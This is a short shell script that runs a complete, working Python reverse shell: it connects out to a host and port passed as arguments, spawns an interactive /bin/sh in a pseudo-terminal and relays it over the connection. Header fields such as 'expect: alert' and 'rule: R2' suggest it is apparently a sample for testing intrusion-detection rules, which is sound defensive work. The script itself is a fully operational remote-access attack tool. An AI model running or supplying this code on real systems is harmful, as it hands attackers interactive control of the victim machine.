#!/bin/sh
# @file python-pty-relay.sh
# @brief Python starts sh in a pseudo-terminal and copies between the terminal and the connection.
# @author Santiago Caicedo
#
# source: the usual fully interactive python shell
# mode: reverse-tcp
# needs: python3
# expect: alert
# rule: R2
# severity: high

exec python3 -c 'import os,pty,select,socket,sys
s=socket.socket();s.connect((sys.argv[1],int(sys.argv[2])))
pid,fd=pty.fork()
if pid==0:
    os.execl("/bin/sh","sh","-i")
while True:
    r,_,_=select.select([s,fd],[],[])
    try:
        if s in r:
            d=s.recv(4096)
            if not d: break
            os.write(fd,d)
        if fd in r:
            d=os.read(fd,4096)
            if not d: break
            s.sendall(d)
    except OSError:
        break' "$1" "$2"
